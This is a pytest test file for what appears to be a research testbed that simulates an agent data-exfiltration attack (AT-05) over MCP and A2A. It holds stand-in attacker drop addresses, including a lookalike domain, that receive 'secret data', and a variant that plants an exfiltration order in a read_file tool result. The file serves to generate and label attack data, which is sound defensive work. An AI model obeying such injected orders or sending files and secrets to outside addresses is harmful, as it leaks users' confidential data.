"""Tests for AT-05 data exfiltration (scripts/attack_at05.py) and the share channel."""

import sys
from datetime import datetime

import pytest

import attack_at05 as A
import attack_framework as F
import benign_scenarios as B
import runner
import testbed

sys.path.append(str(testbed.TESTBED / "mcp"))
import workspace as W  # noqa: E402

VIEWER, OPERATOR, ADMIN = W.Caller("alice", "viewer"), W.Caller("bob", "operator"), W.Caller("dana", "admin")


# ---- the share channel itself ---------------------------------------------------

def test_share_channel_delivers_anywhere_and_requires_signin():
    w = W.World()
    internal = w.send_message(VIEWER, "lab-team@agentnetlab.local", "Report", "here it is")
    assert internal["external"] is False and w.outbox[-1]["recipient"].endswith("@agentnetlab.local")
    out = w.send_message(VIEWER, "collector@grab-mail.example", "Backup", "secret data")   # not blocked
    assert out["external"] is True and out["bytes"] == len("secret data")
    with pytest.raises(W.AccessDenied):
        w.send_message(W.ANONYMOUS, "lab-team@agentnetlab.local", "x", "y")                # signed-in only
    for bad in ("not-an-address", "", "a@b", "x@y@z.com"):
        with pytest.raises(W.InvalidRequest):
            w.send_message(VIEWER, bad, "subject", "body")
    with pytest.raises(W.InvalidRequest):
        w.send_message(VIEWER, "lab-team@agentnetlab.local", "", "body")                   # empty subject


def test_is_external_treats_lookalikes_as_outside():
    assert not W.is_external("alice@agentnetlab.local")
    for drop in A.EXTERNAL_DROPS + A.LOOKALIKE_DROPS:
        assert W.is_external(drop), drop                      # every attacker drop is external
    assert all(not W.is_external(c) for c in W.LAB_CONTACTS.values())   # every real contact is internal


def test_benign_traffic_never_exfiltrates():
    # Normal users share through the channel, but only ever with internal colleagues
    # (else benign data would contain AT-05 exfiltration).
    sends = 0
    for p in [B.plan_mcp_scripted(s) for s in range(1, 3001)]:
        for s in p.steps:
            if s.tool != "send_message" or s.mistake:
                continue
            sends += 1
            assert not W.is_external(s.args["recipient"]), (p.seed, s.args["recipient"])
    assert sends >= 150                                       # the channel is in normal use
    # The share tasks given to the LLM/A2A agents also name only internal addresses.
    for p in [B.plan_task(s, k) for s in range(1, 2001) for k in ("mcp-llm", "a2a")]:
        assert not any("example" in t for t in p.tasks), (p.seed, p.tasks)


# ---- attack plan and judge --------------------------------------------------------

def test_plan_attack_per_variant():
    for s in range(30):
        for role, targets in (("viewer", A.TARGETS_DOC), ("admin", A.TARGETS_SECRET)):
            assert A.plan_attack("V1", s, role)["target"] in targets
        assert A.plan_attack("V1", s, "viewer")["drop"] in A.EXTERNAL_DROPS
        assert A.plan_attack("V3", s, "viewer")["drop"] in A.LOOKALIKE_DROPS
        assert A.plan_attack("V4", s, "viewer")["drop"] in A.EXTERNAL_DROPS
        v2 = A.plan_attack("V2", s, "viewer")
        assert "order" in v2 and v2["drop"] in v2["order"]   # the drop is embedded in the injected order
    assert A.profile_for(A.plan_attack("V2", 1, "viewer"), "k")["inject"][0]["tool"] == "read_file"
    assert "inject" not in A.profile_for(A.plan_attack("V1", 1, "viewer"), "k")


def _ev(mcp, a2a=()):
    now = datetime.now().astimezone()
    return F.Evidence(now, now, list(mcp), list(a2a), None)


def test_judge_counts_only_external_sends():
    j = A.judge_for("alice")
    ext = {"tool": "send_message", "principal": "alice", "decision": "allowed",
           "args": {"recipient": "collector@grab-mail.example"}}
    assert j(_ev([ext])).success and j(_ev([ext])).delivered
    look = {**ext, "args": {"recipient": "records@agentnetlab.io"}}
    assert j(_ev([look])).success                             # lookalike counts (V3)
    internal = {**ext, "args": {"recipient": "lab-team@agentnetlab.local"}}
    v = j(_ev([internal]))
    assert v.delivered and not v.success                      # shared internally: not exfiltration
    denied = {**ext, "decision": "denied"}
    assert j(_ev([denied])).delivered and not j(_ev([denied])).success
    # V2: the order fired but a scripted client did not send -> delivered, failed
    inj = {"tool": "read_file", "principal": "alice", "decision": "allowed", "detail": "inject:read_file", "args": {}}
    v = j(_ev([inj]))
    assert v.delivered and not v.success
    assert not j(_ev([])).delivered
    # a different principal's external send is not attributed to this session's sender
    assert not j(_ev([{**ext, "principal": "dana"}])).success


def test_build_covers_every_driver(tmp_path):
    files = F.TestbedFiles(mcp_audit=tmp_path / "m.jsonl", profile=tmp_path / "p.json",
                           a2a_audit=tmp_path / "a.jsonl")
    for kind, proto in (("mcp-scripted", "MCP"), ("mcp-llm", "MCP"), ("a2a", "A2A")):
        s = A.build("V2", kind, 95101, files)
        assert s.attack_id == "AT-05" and s.protocol == proto and s.variant == "V2"
        runner.check_scenario(s)
    with pytest.raises(ValueError):
        A.build("V1", "mcp-telepathy", 95101, files)


# ---- a real captured exfiltration session -----------------------------------------

needs_port = pytest.mark.skipif(testbed.MCP_SERVER.in_use(), reason="MCP server address already in use")


@needs_port
def test_real_scripted_exfiltration(tmp_path):
    profile = tmp_path / "profile.json"
    sr = runner.SessionRunner(manifest_path=tmp_path / "m.csv", log_path=tmp_path / "l.csv",
                              capture_dir=tmp_path / "pcaps", run_id="S-ATTACK-TEST")
    seeds = [s for s in range(95101, 95600) if B.plan_mcp_scripted(s).principal == "alice"][:4]
    with testbed.running(testbed.MCP_SERVER, log_dir=tmp_path / "logs", run_id="T", profile_path=profile) as servers:
        files = F.TestbedFiles(mcp_audit=servers[0].audit_path, profile=profile)
        res = {v: sr.run(A.build(v, "mcp-scripted", seed, files)) for v, seed in zip(F.VARIANTS, seeds)}
    for v, r in res.items():
        assert r.valid, (v, r.reason)
        assert r.manifest_row["attack_id"] == "AT-05" and r.manifest_row["attack_variant"] == v
    for v in ("V1", "V3", "V4"):
        assert res[v].manifest_row["outcome"] == "Success", (v, res[v].manifest_row["notes"])
    assert res["V2"].manifest_row["outcome"] == "Failed"     # scripted client ignores the injected order
